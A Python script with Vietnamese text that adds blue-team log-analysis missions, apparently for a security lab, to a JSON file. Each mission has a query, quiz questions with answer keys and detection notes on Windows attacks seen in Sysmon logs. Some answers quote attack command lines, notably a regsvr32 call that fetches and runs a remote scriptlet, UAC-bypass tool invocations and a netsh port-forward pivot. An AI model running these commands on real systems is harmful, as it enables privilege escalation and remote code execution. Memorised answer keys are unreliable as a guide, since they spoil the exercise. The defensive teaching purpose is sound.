"""Thêm các mission đã kiểm chứng vào missions.json, bỏ qua mission trùng tiêu đề.

CẢNH BÁO: đây là bản ghi lần đầu soạn nội dung, không phải nguồn sự thật nữa.
missions.json sau đó đã được biên tập tay (sửa câu chữ, bỏ gạch ngang), nên nếu
chạy lại tệp này thì phần chữ trong các mission dưới đây sẽ quay về bản cũ. Muốn
thêm mission mới thì viết thêm vào missions.json, hoặc sửa chữ ở đây trước rồi mới chạy.
"""
import json, os

PATH = "/home/user/lab/missions.json"


def q(question, place, accept, answer):
    return {"q": question, "place": place, "accept": accept, "answer": answer}


def o(question, place, answer):
    return {"q": question, "place": place, "type": "open", "answer": answer}


NEW = [
  {
    "title": "UACME #22 — DLL hijack comctl32 trong consent.exe",
    "tactic": "Privilege Escalation (T1548.002 / T1574.002)",
    "file": "Privilege Escalation/Sysmon_UACME_22.evtx",
    "hint": "Đọc theo thứ tự thời gian: UACME.exe → Sysmon 11 (file được tạo) → Sysmon 7 (DLL được load) → Sysmon 10 (process bị mở).",
    "command": "Get-WinEvent -Path \"Privilege Escalation/Sysmon_UACME_22.evtx\" -Oldest | Format-Table TimeCreated,Id,Image,TargetFilename,ImageLoaded,TargetImage,GrantedAccess",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["19"]], "19 event, tất cả ở channel Sysmon."),
      q("Tool được chạy để bypass UAC tên gì?", "tên file .exe", [["uacme"]], "UACME.exe (C:\\Users\\IEUser\\Desktop\\UACME.exe), command line: UACME.exe 22 → module #22 của UACME."),
      q("DLL bị hijack tên gì?", "tên file .dll", [["comctl32"]], "comctl32.dll, được ghi vào C:\\Users\\IEUser\\AppData\\Local\\Temp\\comctl32.dll (Sysmon 11, do explorer.exe tạo)."),
      q("Process nào load DLL lạ đó (Sysmon 7)?", "tên process", [["consent"]], "consent.exe — nó load C:\\Windows\\System32\\consent.exe.local\\amd64_microsoft.windows.common-controls_…\\comctl32.dll, tức là DLL đặt cạnh consent.exe để được ưu tiên nạp."),
      q("Process cuối cùng được tạo với quyền cao (Sysmon 10 GrantAccess 0x1fffff)?", "tên process", [["cmd"]], "cmd.exe: consent.exe mở cmd.exe với GrantedAccess 0x1fffff (full access) → cmd chạy elevated mà không có prompt UAC."),
      o("Vì sao UACME #22 lại lợi dụng được consent.exe?", "tự luận",
        "consent.exe là process auto-elevate (chạy ở mức High/System) được Windows tự bật khi hiện hộp thoại UAC. Nếu attacker đặt một comctl32.dll độc hại vào thư mục 'consent.exe.local' (DLL search order / dot-local redirection), consent.exe sẽ load DLL đó thay vì bản trong System32 → code chạy với quyền của consent.exe, và nó khởi tạo cmd.exe elevated. Vì consent.exe là binary tin cậy của Microsoft nên không cần vượt qua prompt nào; UAC hoàn toàn bị bỏ qua. Detection: Sysmon 11 (file .dll rơi vào %TEMP% hoặc thư mục *.exe.local) + Sysmon 7 (consent.exe load comctl32 ngoài System32) + Sysmon 1/10 (consent.exe → cmd.exe).")
    ]
  },
  {
    "title": "UACME #59 — auto-elevated Taskmgr + appinfo service",
    "tactic": "Privilege Escalation (T1548.002)",
    "file": "Privilege Escalation/UACME_59_Sysmon.evtx",
    "hint": "Chú ý chuỗi parent: Akagi_64.exe → taskmgr.exe → cmd.exe, và Sysmon 10 có SourceImage là svchost.exe (appinfo).",
    "command": "Get-WinEvent -Path \"Privilege Escalation/UACME_59_Sysmon.evtx\" -Oldest | Format-List TimeCreated,Id,SourceImage,TargetImage,GrantedAccess,Image,CommandLine,ParentImage",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["7"]], "7 event: 5×Sysmon 10, 2×Sysmon 1."),
      q("Binary tấn công (SourceImage của event 10 đầu tiên) nằm ở đâu?", "đoạn đường dẫn đặc trưng", [["akagi"], ["uacme"]], "C:\\Users\\bouss\\Downloads\\UACME-3.2.6\\Source\\Akagi\\output\\x64\\Debug\\Akagi_64.exe — Akagi_64.exe là wrapper của UACME, chạy lệnh: Akagi_64.exe 59 cmd.exe."),
      q("Process nào (có sẵn, auto-elevate) là parent của cmd.exe?", "tên process", [["taskmgr"]], "taskmgr.exe (C:\\Windows\\System32\\Taskmgr.exe) — một process auto-elevate được dùng làm bàn đạp."),
      q("GrantedAccess khi Akagi_64.exe mở cmd.exe?", "ví dụ 0x1410", [["1410|0x1410"]], "0x1410 (VM_READ + QUERY_INFORMATION + QUERY_LIMITED_INFORMATION) — dấu hiệu process injection vào cmd.exe."),
      q("Process nào chạy dưới SYSTEM truy cập explorer.exe (dll appinfo trong CallTrace)?", "tên process", [["svchost"]], "svchost.exe — CallTrace có c:\\windows\\system32\\appinfo.dll, tức service Application Information (chạy SYSTEM) đang bị điều khiển, GrantedAccess 0x1014c0."),
      o("Tóm tắt chuỗi leo thang trong file này trong 2 câu.", "tự luận",
        "Akagi_64.exe (UACME #59) lợi dụng một process auto-elevate có sẵn (taskmgr.exe) để tạo cmd.exe ở mức High thay vì hiện prompt UAC; đồng thời service appinfo (svchost -k netsvcs, chạy SYSTEM) bị dùng để thao tác trên explorer.exe, nên token cuối cùng có thể đạt SYSTEM. Trong log: Sysmon 1 (Akagi_64 → taskmgr → cmd) + Sysmon 10 với SourceImage svchost/appinfo → explorer.exe. Detection dựa trên parent-child bất thường (taskmgr sinh cmd.exe) và việc process người dùng mở cmd.exe với quyền cao.")
    ]
  },
  {
    "title": "UAC bypass qua key mscfile (CompMgmtLauncher)",
    "tactic": "Privilege Escalation (T1548.002 / T1546.015)",
    "file": "Privilege Escalation/sysmon_13_1_compmgmtlauncherUACBypass.evtx",
    "hint": "Registry key bị sửa nằm dưới HKCU\\…\\mscfile\\shell\\open\\command; process khởi chạy sau đó là một binary auto-elevate của Windows.",
    "command": "Get-WinEvent -Path \"Privilege Escalation/sysmon_13_1_compmgmtlauncherUACBypass.evtx\" -Oldest | Format-List TimeCreated,Id,EventType,TargetObject,Details,Image,ParentImage,CommandLine",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["4"]], "4 event: 3×Sysmon 1, 1×Sysmon 13."),
      q("Registry key (TargetObject) bị sửa chứa từ khoá gì?", "một từ khoá trong đường dẫn key", [["mscfile"]], "HKU\\S-1-5-21-…\\_CLASSES\\mscfile\\shell\\open\\command\\(Default) — key quyết định chương trình mở file .msc."),
      q("Giá trị mới được ghi vào key đó là gì?", "đường dẫn chương trình", [["cmd"]], "c:\\Windows\\System32\\cmd.exe — thay vì mmc.exe."),
      q("Process nào đã khởi chạy cmd.exe với quyền cao?", "tên process", [["compmgmtlauncher"]], "CompMgmtLauncher.exe (C:\\Windows\\System32\\CompMgmtLauncher.exe) — binary auto-elevate, nó đọc key mscfile rồi chạy cmd.exe → elevated, không có prompt."),
      q("Script/tool dùng để setup bypass (parent của python.exe)?", "tên script", [["winpwnage"]], "python winpwnage.py -u uac -i 9 -p c:\\Windows\\System32\\cmd.exe — module UAC #9 của WinPwnage."),
      o("Detection cho kỹ thuật này nên đặt ở đâu?", "tự luận",
        "Hai chỗ: (1) Registry — Sysmon 13/14 hoặc audit Object Access: bất kỳ ghi vào HKCU\\Software\\Classes\\mscfile\\shell\\open\\command, \\exefile\\shell\\open\\command, \\ms-settings\\… (các key 'file association hijack'); (2) Process — Sysmon 1: CompMgmtLauncher.exe / eventvwr.exe / sdclt.exe / fodhelper.exe sinh cmd.exe hoặc powershell.exe. Cả hai đều là auto-elevate binary nên child process có IntegrityLevel High/System trong khi parent là process người dùng.")
    ]
  },
  {
    "title": "Rotten Potato từ webshell IIS → SYSTEM",
    "tactic": "Privilege Escalation (T1134.001)",
    "file": "Privilege Escalation/privesc_rotten_potato_from_webshell_metasploit_sysmon_1_8_3.evtx",
    "hint": "Bắt đầu từ w3wp.exe (IIS app pool), để ý Sysmon 8 (CreateRemoteThread) và kết nối tới port 135.",
    "command": "Get-WinEvent -Path \"Privilege Escalation/privesc_rotten_potato_from_webshell_metasploit_sysmon_1_8_3.evtx\" -Oldest | Format-Table TimeCreated,Id,Image,SourceImage,TargetImage,User,DestinationPort",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["13"]], "13 event: 7×Sysmon 3, 2×1, 2×10, 2×8."),
      q("Process cha (webshell) là gì?", "tên process", [["w3wp"]], "C:\\Windows\\System32\\inetsrv\\w3wp.exe — worker process của IIS, tức attacker đã có code chạy qua webshell."),
      q("User của notepad.exe lần chạy đầu?", "tên account", [["apppool"]], "IIS APPPOOL\\DefaultAppPool — quyền thấp nhưng có SeImpersonatePrivilege."),
      q("Sysmon Event ID của CreateRemoteThread là gì?", "Event ID", [["8"]], "8 — xuất hiện 2 lần, từ w3wp.exe vào notepad.exe."),
      q("notepad.exe kết nối ra port nào (Sysmon 3) để khai thác DCOM/RPC?", "số port", [["135"]], "135 (RPC endpoint mapper) — bước 'potato' mời SYSTEM token qua DCOM."),
      q("User của notepad.exe sau khi leo thang?", "tên account", [["system"]], "NT AUTHORITY\\SYSTEM — token đã bị impersonate thành công."),
      o("Vì sao SeImpersonatePrivilege + DCOM là combo leo thang kinh điển?", "tự luận",
        "Account chạy service (IIS app pool, MSSQL, …) có SeImpersonatePrivilege → được phép mượn token của client kết nối tới nó. Potato family (Rotten/Juicy/Rogue/EfsPotato) tạo một listener cục bộ, dùng DCOM/RPC (port 135, hoặc EFSRPC) để dụ một process chạy dưới SYSTEM xác thực tới listener đó, rồi impersonate token SYSTEM thu được. Dấu vết: w3wp → notepad (process con lạ), Sysmon 8 (CreateRemoteThread) và Sysmon 3 tới 135, cuối cùng process có User = NT AUTHORITY\\SYSTEM nhưng parent là process quyền thấp.")
    ]
  },
  {
    "title": "Unquoted service path → C:\\program.exe",
    "tactic": "Privilege Escalation (T1574.009)",
    "file": "Privilege Escalation/privesc_unquoted_svc_sysmon_1_11.evtx",
    "hint": "Tìm event Sysmon 11 có TargetFilename ngắn bất thường ở gốc ổ C:.",
    "command": "Get-WinEvent -Path \"Privilege Escalation/privesc_unquoted_svc_sysmon_1_11.evtx\" -Oldest | ? { $_.Id -eq 11 } | Format-Table TimeCreated,Image,TargetFilename",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["87"]], "87 event: 79×Sysmon 1, 8×Sysmon 11."),
      q("File được tạo ở gốc ổ C: để lợi dụng lỗi? (tên file)", "tên file", [["program", "exe"]], "C:\\program.exe — tên 'chia nhỏ' của một đường dẫn service không được quote, ví dụ C:\\Program Files\\Some Service\\svc.exe."),
      q("Sysmon Event ID của FileCreate là gì?", "Event ID", [["11"]], "11 (File created) — 8 lần trong file."),
      q("Kỹ thuật này có tên chung là gì?", "một từ khoá", [["unquoted"], ["duong dan"], ["service path"]], "Unquoted Service Path (T1574.009): đường dẫn service chứa dấu cách nhưng không có ngoặc kép, Windows sẽ thử lần lượt C:\\Program.exe, C:\\Program Files\\Some.exe, …"),
      o("Vì sao đặt file ở C:\\program.exe lại dẫn tới quyền SYSTEM?", "tự luận",
        "Khi service có ImagePath dạng C:\\Program Files\\Some Service\\svc.exe (không quote) và chạy dưới LocalSystem, Windows thử mở theo thứ tự các 'tiền tố' cách nhau bởi dấu cách: C:\\Program.exe → C:\\Program Files\\Some.exe → …. Nếu attacker ghi được C:\\Program.exe và service được restart, file của attacker sẽ chạy dưới quyền service (thường SYSTEM). Detection: Sysmon 11 với TargetFilename ngắn ở gốc ổ đĩa (C:\\*.exe), hoặc file .exe mới xuất hiện trong thư mục cha của service; và kiểm tra ImagePath thiếu quote trong registry service.")
    ]
  },
  {
    "title": "SID History injection (4765)",
    "tactic": "Privilege Escalation (T1134.005)",
    "file": "Privilege Escalation/4765_sidhistory_add_t1178.evtx",
    "hint": "File chỉ có 3 event: 4661 (handle tới object), 4765 (SID history added), 4658 (handle closed).",
    "command": "Get-WinEvent -Path \"Privilege Escalation/4765_sidhistory_add_t1178.evtx\" -Oldest | Format-List TimeCreated,Id,SubjectUserName,TargetUserName,ObjectName,AccessMask",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event, tất cả ở Security log của DC."),
      q("Event ID nào báo SID History được thêm vào một account?", "Event ID", [["4765"]], "4765 — \"SID History was added to an account\"."),
      q("Account bị thêm SID History?", "tên account", [["andrei"]], "Andrei."),
      q("Ai thực hiện hành động?", "tên account", [["administrator"]], "Administrator (miền maincorp.local) — account có quyền cao trên DC."),
      q("Object bị truy cập trong event 4661 (domain nào)?", "một phần tên domain", [["maincorp"]], "DC=maincorp,DC=local."),
      o("SID History injection để làm gì trong tấn công?", "tự luận",
        "SID History là thuộc tính dùng khi migrate account giữa các domain: nó giữ lại SID cũ để user vẫn truy cập tài nguyên cũ. Kẻ tấn công (hoặc công cụ như Mimikatz 'sid::add', PowerView) ghi SID của một group đặc quyền (Domain Admins / Enterprise Admins) vào SID History của một account mình kiểm soát → account đó được cấp mọi quyền của SID kia mà không cần vào group thật (khó thấy trong danh sách group). Detection: 4765 (và 4766 nếu fail), 4661/4662 trên object nếu audit DS access bật, cùng với việc account bất thường có TokenGroups chứa SID lạ.")
    ]
  },
  {
    "title": "DCSync — 4662 + GUID replication",
    "tactic": "Credential Access (T1003.006)",
    "file": "Credential Access/CA_DCSync_4662.evtx",
    "hint": "Đọc kỹ Properties: các GUID trong đó chính là 'quyền' mà account đã dùng.",
    "command": "Get-WinEvent -Path \"Credential Access/CA_DCSync_4662.evtx\" -Oldest | Format-List TimeCreated,SubjectUserName,ObjectName,AccessMask,Properties",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event, đều là 4662 (Security)."),
      q("Event ID ghi nhận truy cập object của AD?", "Event ID", [["4662"]], "4662 — An operation was performed on an object."),
      q("AccessMask của các event?", "ví dụ 0x100", [["100|0x100"]], "0x100 = Control Access (mở quyền truy cập đặc biệt trên object)."),
      q("GUID quyền replication xuất hiện trong Properties (bắt đầu bằng 1131f6aa…)?", "GUID", [["1131f6aa"]], "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2 = DS-Replication-Get-Changes."),
      q("Account đã thực hiện?", "tên account", [["administrator"]], "Administrator — nhưng trên DC, bất kỳ account không phải DC machine account mà gọi replication đều đáng nghi."),
      o("Vì sao 4662 + 0x100 + DS-Replication-Get-Changes là chữ ký của DCSync?", "tự luận",
        "DCSync không đụng vào lsass của DC mà giả làm một DC khác, gọi RPC DRSUAPI để 'sao chép' dữ liệu replication → nhận được hash của mọi account (kể cả krbtgt). Muốn vậy phải có quyền DS-Replication-Get-Changes (1131f6aa-…) và thường kèm DS-Replication-Get-Changes-All (1131f6ad-…) trên domain object — chính là hai GUID trong Properties; AccessMask 0x100 (Control Access). Vì vậy rule detection chính là 4662 với hai GUID này, và account gọi không phải là DC$ (đối chiếu SubjectUserName / machine account của DC) — trong file này là Administrator, tức account người dùng đang kéo hash từ DC.")
    ]
  },
  {
    "title": "Kerberos password spray (4768/4771)",
    "tactic": "Credential Access (T1110.003)",
    "file": "Credential Access/kerberos_pwd_spray_4771.evtx",
    "hint": "Đếm theo Event ID và theo Status: 0x6 khác 0x18 rất quan trọng khi phân biệt user enumeration và brute force.",
    "command": "Get-WinEvent -Path \"Credential Access/kerberos_pwd_spray_4771.evtx\" -Oldest | Format-Table TimeCreated,Id,TargetUserName,Status,IpAddress",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["12"]], "12 event: 9×4768, 2×4771, 1×1102."),
      q("Có bao nhiêu event 4771 (pre-auth failed)?", "số nguyên", [["2"]], "2 event 4771."),
      q("Status 0x6 trong 4768 nghĩa là gì?", "mô tả ngắn", [["0x6"], ["client not found"], ["khong ton tai"], ["not found"], ["khong hop le"]], "0x6 = KDC_ERR_C_PRINCIPAL_UNKNOWN: user KHÔNG tồn tại (user enumeration)."),
      q("Status 0x18 trong 4771 nghĩa là gì?", "mô tả ngắn", [["0x18"], ["bad password"], ["sai mat khau"], ["pre-auth failed"], ["wrong password"]], "0x18 = KDC_ERR_PREAUTH_FAILED: user tồn tại nhưng mật khẩu sai."),
      q("IP nguồn của các lần thử?", "địa chỉ IP", [["172.16.66.1"]], "172.16.66.1 — một máy duy nhất thử nhiều account."),
      q("Account tên bất thường (không phải account hệ thống) xuất hiện trong 4771?", "tên account", [["backdoor"]], "'backdoor' — ngoài Administrator, admin, HD01."),
      o("Vì sao password spray khó bị phát hiện hơn brute force một account?", "tự luận",
        "Brute force dồn nhiều mật khẩu vào MỘT account → nhanh chạm ngưỡng lockout và rất ồn. Spray dùng MỘT (hoặc vài) mật khẩu phổ biến cho NHIỀU account → mỗi account chỉ có 1–2 lần sai nên không bị lockout, và nếu đếm theo account thì không thấy gì. Phải phát hiện theo chiều ngược lại: cùng một IP/user-agent, số lượng account khác nhau bị fail trong cửa sổ ngắn; hoặc tỉ lệ 4768 Status 0x6 (user không tồn tại) tăng vọt — dấu hiệu đang dò danh sách account.")
    ]
  },
  {
    "title": "Truy cập LSASS qua object auditing (4656/4663)",
    "tactic": "Credential Access (T1003.001)",
    "file": "Credential Access/CA_hashdump_4663_4656_lsass_access.evtx",
    "hint": "Đây là góc nhìn Security log (audit object access), không phải Sysmon — so sánh AccessMask và ProcessName.",
    "command": "Get-WinEvent -Path \"Credential Access/CA_hashdump_4663_4656_lsass_access.evtx\" -Oldest | Format-List TimeCreated,Id,SubjectUserName,ObjectName,AccessMask,ProcessName",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["2"]], "2 event: 1×4656, 1×4663."),
      q("Hai Event ID trong file là gì?", "hai số, cách nhau dấu phẩy", [["4656", "4663"]], "4656 (handle được yêu cầu) và 4663 (truy cập object)."),
      q("File/đối tượng bị truy cập?", "tên file", [["lsass"]], "\\Device\\HarddiskVolume1\\Windows\\System32\\lsass.exe."),
      q("Process nào thực hiện truy cập?", "tên process", [["cscript"]], "cscript.exe (C:\\Windows\\System32\\cscript.exe) — script VBS/JS đang đọc LSASS."),
      q("Account thực hiện?", "tên account", [["ieuser"]], "IEUser."),
      q("AccessMask trong event 4663?", "ví dụ 0x10", [["10|0x10"]], "0x10 = PROCESS_VM_READ (đọc memory)."),
      o("Security log (4656/4663) khác Sysmon 10 ở điểm nào khi điều tra LSASS?", "tự luận",
        "Sysmon 10 (ProcessAccess) bật là có, ghi mọi truy cập process và có CallTrace → nhìn được module gọi (rất mạnh để attribution). Security 4656/4663 chỉ ghi khi bật 'Audit Object Access' + SACL trên file lsass.exe (hoặc bật audit handle), nên dữ liệu thưa hơn, nhưng là nguồn duy nhất nếu máy không có Sysmon; nó cho biết chính xác AccessMask (0x1f3fff khi mở handle, 0x10 khi đọc), SubjectUserName và process name. Điều tra thật nên đối chiếu cả hai: 4663 (đọc) + Sysmon 10 (CallTrace) + 4688 (process cha của cscript).")
    ]
  },
  {
    "title": "Mimikatz chạy trong PowerShell (Babyshark)",
    "tactic": "Credential Access (T1003.001 / T1059.001)",
    "file": "Credential Access/babyshark_mimikatz_powershell.evtx",
    "hint": "Ngoài Sysmon 10, hãy xem Sysmon 7: hai DLL mà mimikatz luôn nạp khi đọc credential.",
    "command": "Get-WinEvent -Path \"Credential Access/babyshark_mimikatz_powershell.evtx\" -Oldest | ? { $_.Id -in 7,10 } | Format-Table TimeCreated,Id,Image,ImageLoaded,TargetImage,GrantedAccess",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["33"]], "33 event (Sysmon 1,3,4,5,7,10,11,12,16 — bao gồm cả Sysmon tự khởi động lại)."),
      q("Process nào truy cập lsass.exe?", "tên process", [["powershell"]], "powershell.exe — Invoke-Mimikatz chạy in-memory trong PowerShell."),
      q("Hai DLL đáng ngờ được powershell.exe nạp (Sysmon 7)?", "hai tên, cách nhau dấu phẩy", [["cryptdll", "samlib"]], "cryptdll.dll và samlib.dll — hai thư viện mimikatz dùng để giải mã hash/credential; powershell bình thường hiếm khi nạp."),
      q("GrantedAccess khi powershell mở lsass?", "ví dụ 0x1010", [["1010|0x1010"]], "0x1010."),
      q("User chạy powershell?", "tên account", [["ieuser"]], "IEWIN7\\IEUser."),
      o("Vì sao 'powershell.exe nạp cryptdll.dll + samlib.dll' là IOC tốt hơn 'powershell.exe mở lsass'?", "tự luận",
        "Nhiều sản phẩm AV/EDR hợp pháp cũng đọc lsass (nên 'powershell mở lsass' có false positive nhất định). Nhưng cryptdll.dll + samlib.dll là bộ thư viện chỉ mimikatz (và biến thể) cần để parse SAM/credential; PowerShell thông thường không nạp chúng. Vì vậy rule: Sysmon 7 với Image=powershell.exe và ImageLoaded ∈ {cryptdll.dll, samlib.dll, vaultcli.dll (cho vault)} có độ chính xác rất cao, đặc biệt khi kết hợp Sysmon 10 (0x1010) cùng process đó.")
    ]
  },
  {
    "title": "Timestomp file trong Startup",
    "tactic": "Defense Evasion (T1070.006 / T1547.001)",
    "file": "Defense Evasion/sysmon_2_11_evasion_timestomp_MACE.evtx",
    "hint": "File có 2 event: một FileCreate và một 'File creation time changed' trên cùng một đường dẫn.",
    "command": "Get-WinEvent -Path \"Defense Evasion/sysmon_2_11_evasion_timestomp_MACE.evtx\" -Oldest | Format-List TimeCreated,Id,Image,TargetFilename,CreationUtcTime,PreviousCreationUtcTime",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["2"]], "2 event: 1×Sysmon 11, 1×Sysmon 2."),
      q("File được tạo tên gì?", "tên file", [["bs", "ps1"]], "bs.ps1 — một PowerShell script."),
      q("File đó nằm trong thư mục nào (dùng cho persistence)?", "tên thư mục", [["startup"]], "…\\Start Menu\\Programs\\Startup\\ — mọi file ở đây chạy khi user đăng nhập."),
      q("Sysmon Event ID của 'File creation time changed'?", "Event ID", [["2"]], "2 — 1 trong những event ít gặp nhất của Sysmon, gần như chỉ có timestomping."),
      q("Process nào đã đổi thời gian tạo file?", "tên process", [["explorer"]], "C:\\Windows\\Explorer.EXE."),
      o("Timestomp nhằm mục đích gì và làm sao phát hiện?", "tự luận",
        "Timestomp (T1070.006) sửa $STANDARD_INFORMATION của file để thời gian 'trông cũ' hơn, hòng lẫn vào file hệ thống và né các kiểm tra 'file mới trong 30 ngày'. Công cụ như SetMace/Metamorphic làm được việc này. Detection: Sysmon event 2 (File creation time changed) — hiếm và gần như không có false positive; hoặc so sánh $STANDARD_INFORMATION với $FILE_NAME trong MFT (hai timestamp lệch nhau là dấu hiệu). Trong file này attacker vừa tạo file persistence ở Startup vừa sửa thời gian → hai Sysmon 11/2 liền nhau trên cùng TargetFilename.")
    ]
  },
  {
    "title": "Xoá System log (event 104)",
    "tactic": "Defense Evasion (T1070.001)",
    "file": "Defense Evasion/DE_104_system_log_cleared.evtx",
    "hint": "Chỉ 1 event — nhưng nó là cặp song sinh của 1102 ở Security log.",
    "command": "Get-WinEvent -Path \"Defense Evasion/DE_104_system_log_cleared.evtx\" -Oldest | Format-List TimeCreated,Id,ProviderName,LogName,Message",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["1"]], "Đúng 1 event."),
      q("Event ID của 'log file was cleared' ở System log?", "Event ID", [["104"]], "104."),
      q("Event đó nằm ở channel nào?", "tên channel", [["system"]], "System."),
      q("Provider ghi event này?", "một phần tên provider", [["eventlog"]], "Microsoft-Windows-Eventlog."),
      o("1102 và 104 khác nhau thế nào?", "tự luận",
        "Cùng là 'audit log was cleared' nhưng khác channel và khác provider: 1102 do Microsoft-Windows-Security-Auditing ghi vào Security log (log của chính hành vi audit), còn 104 do Microsoft-Windows-Eventlog ghi vào System log và có tham số tên log bị xoá (ví dụ 'System', 'Application', 'Security'). Kẻ tấn công thường clear cả hai; nếu chỉ có 104 mà không có 1102 thì có thể Security log đã bị xoá trước. Khi điều tra phải xem cả hai + 'Get-WinEvent -ListLog' trạng thái log và event 1100 (log service stopped)."
      )
    ]
  },
  {
    "title": "netsh portproxy làm pivot RDP",
    "tactic": "Defense Evasion / C2 (T1090.001)",
    "file": "Defense Evasion/de_portforward_netsh_rdp_sysmon_13_1.evtx",
    "hint": "Đọc command line của netsh và key registry mà nó ghi: cặp listen → connect.",
    "command": "Get-WinEvent -Path \"Defense Evasion/de_portforward_netsh_rdp_sysmon_13_1.evtx\" -Oldest | Format-List TimeCreated,Id,Image,CommandLine,TargetObject,Details,ParentImage",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event: 2×Sysmon 1, 1×Sysmon 13."),
      q("Netsh được dùng với tham số nào (từ khoá chính)?", "một từ khoá", [["portproxy"], ["v4tov4"]], "netsh interface portproxy add v4tov4 listenport=8001 listenaddress=1.2.3.4 connectport=3389 connectaddress=1.2.3.5."),
      q("Port mà attacker mở để nghe (listenport)?", "số port", [["8001"]], "8001."),
      q("Port đích được forward tới?", "số port", [["3389"]], "3389 — chính là RDP."),
      q("Registry key mà Sysmon 13 ghi nhận?", "một phần đường dẫn key", [["portproxy"]], "HKLM\\System\\CurrentControlSet\\services\\PortProxy\\v4tov4\\tcp\\1.2.3.4/8001, Details = 1.2.3.5/3389."),
      o("Vì sao netsh portproxy là kỹ thuật ưa thích để pivot?", "tự luận",
        "Vì nó là công cụ có sẵn của Windows, không cần cài thêm gì: attacker mở một port trên máy bị chiếm (8001) và chuyển tiếp vào RDP (3389) của máy nội bộ tiếp theo — từ ngoài chỉ thấy 'netsh.exe' và một port lạ, không thấy tool tunnel. Cấu hình lưu bền trong registry PortProxy nên tồn tại qua reboot, và traffic là RDP hợp lệ nên khó bị chặn. Detection: Sysmon 1 với netsh + 'portproxy'/'v4tov4', Sysmon 13 trên key PortProxy, hoặc kiểm tra netsh interface portproxy show all trên host.")
    ]
  },
  {
    "title": "Đổi PowerShell ExecutionPolicy + bật channel CAPI2",
    "tactic": "Defense Evasion (T1562.001)",
    "file": "Defense Evasion/de_powershell_execpolicy_changed_sysmon_13.evtx",
    "hint": "Cả 5 event đều là Sysmon 13 (SetValue) — đọc TargetObject và Details.",
    "command": "Get-WinEvent -Path \"Defense Evasion/de_powershell_execpolicy_changed_sysmon_13.evtx\" -Oldest | Format-Table TimeCreated,Image,TargetObject,Details",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["5"]], "5 event, tất cả là Sysmon 13 (Registry value set)."),
      q("Giá trị ExecutionPolicy được đặt thành gì?", "một từ", [["unrestricted"]], "Unrestricted (mặc định an toàn hơn là RemoteSigned/Restricted)."),
      q("Key registry bị sửa chứa từ khoá gì?", "một từ khoá", [["executionpolicy"]], "HKLM\\SOFTWARE\\Microsoft\\PowerShell\\1\\ShellIds\\Microsoft.PowerShell\\ExecutionPolicy."),
      q("Ngoài ExecutionPolicy, channel log nào bị bật trong file?", "một từ khoá", [["capi2"]], "Microsoft-Windows-CAPI2/Operational (Enabled = 1) — bật thêm log để debug/che dấu hoạt động certificate."),
      o("Vì sao 'ExecutionPolicy = Unrestricted' vẫn đáng báo động dù nó không phải ranh giới bảo mật?", "tự luận",
        "ExecutionPolicy chỉ là lớp bảo vệ lỏng (bypass bằng -ExecutionPolicy Bypass / -EncodedCommand / IEX), nhưng việc một tiến trình đổi nó thành Unrestricted là thay đổi cấu hình bảo mật không phải do admin thực hiện: đó là hành vi điển hình của script post-exploitation (T1562.001) giúp mọi script sau đó chạy mà không bị nhắc. Giá trị đáng ngờ: Unrestricted/Bypass. Detection: Sysmon 13 với TargetObject chứa \\ShellIds\\Microsoft.PowerShell\\ExecutionPolicy (hoặc policy registry tương ứng), và nên kèm 4104/4103 để thấy script vừa chạy.")
    ]
  },
  {
    "title": "regsvr32 Squiblydoo — tải .sct từ Internet",
    "tactic": "Execution (T1218.010)",
    "file": "Execution/exec_sysmon_lobin_regsvr32_sct.evtx",
    "hint": "Chú ý tham số /i: trỏ tới URL và scrobj.dll — đây là chữ ký của Squiblydoo.",
    "command": "Get-WinEvent -Path \"Execution/exec_sysmon_lobin_regsvr32_sct.evtx\" -Oldest | Format-List TimeCreated,Id,Image,CommandLine,ParentImage,DestinationIp,DestinationPort",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event: 2×Sysmon 1, 1×Sysmon 3."),
      q("Command line của regsvr32?", "một phần command line", [["scrobj"], ["regsvr32", "pastebin"]], "regsvr32.exe /u /s /i:http://pastebin.com/raw/H4A4iDTA scrobj.dll — /i:URL khiến scrobj.dll tải và thực thi scriptlet từ xa."),
      q("Tên miền/IP mà regsvr32 kết nối ra?", "tên miền hoặc IP", [["pastebin"], ["104.20.208.21"]], "pastebin.com (104.20.208.21)."),
      q("Port đích?", "số port", [["80"]], "80 (HTTP)."),
      q("Kỹ thuật này có biệt danh là gì?", "một từ", [["squiblydoo"]], "Squiblydoo."),
      q("Process con được tạo bởi regsvr32?", "tên process", [["cmd"]], "cmd.exe — child của regsvr32, dấu hiệu scriptlet đã thực thi."),
      o("Vì sao regsvr32 /i:URL scrobj.dll vừa 'fileless' vừa né được allowlisting?", "tự luận",
        "regsvr32.exe là binary ký của Microsoft nằm trong System32 → allowlisting theo đường dẫn/hash không chặn. Payload không được ghi thành file .exe: nó là scriptlet XML (.sct) tải qua HTTP và được scrobj.dll (COM Scriptlet) thông dịch trong bộ nhớ, nên không có file thực thi trên đĩa để antivirus quét. Đó là lý do kỹ thuật này (Squiblydoo, T1218.010) tồn tại từ 2016 và vẫn hiệu quả. Detection: Sysmon 1 với regsvr32 + '/i:http' hoặc 'scrobj.dll', Sysmon 3 (kết nối ra ngoài từ regsvr32), và việc regsvr32 sinh cmd.exe/powershell.exe.")
    ]
  },
  {
    "title": "msxsl.exe chạy XSL độc từ share UNC",
    "tactic": "Execution (T1220)",
    "file": "Execution/exec_msxsl_xsl_sysmon_1_7.evtx",
    "hint": "msxsl.exe không có trong Windows mặc định — hãy xem nó được chạy từ đâu.",
    "command": "Get-WinEvent -Path \"Execution/exec_msxsl_xsl_sysmon_1_7.evtx\" -Oldest | Format-List TimeCreated,Id,Image,ImageLoaded,CommandLine,ParentImage",
    "questions": [
